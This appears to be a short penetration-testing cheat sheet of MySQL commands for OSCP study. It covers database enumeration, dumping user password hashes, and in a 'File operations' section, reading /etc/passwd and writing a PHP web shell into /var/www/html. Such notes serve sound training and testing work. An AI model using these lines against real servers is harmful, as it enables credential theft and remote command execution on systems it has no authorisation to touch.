# MySQL Commands

```sql
select version();                         -- version and OS
show databases;
use <database>;
show tables;
show columns from <table>;
select * from <table>;
select * from <table> where <column> = "<string>";
```

## Users and privileges

```sql
select user, authentication_string from mysql.user;
show grants for current_user();
select user, host from mysql.user;        -- who can connect from where
```

## File operations

```sql
select load_file('/etc/passwd');
select '<?php system($_GET["c"]); ?>' into outfile '/var/www/html/shell.php';
select @@plugin_dir;
select @@secure_file_priv;                -- empty = no restriction
```

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3306 MySQL/MySQL|MySQL]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/3306 MySQL/MySQL Attacks|MySQL Attacks]]
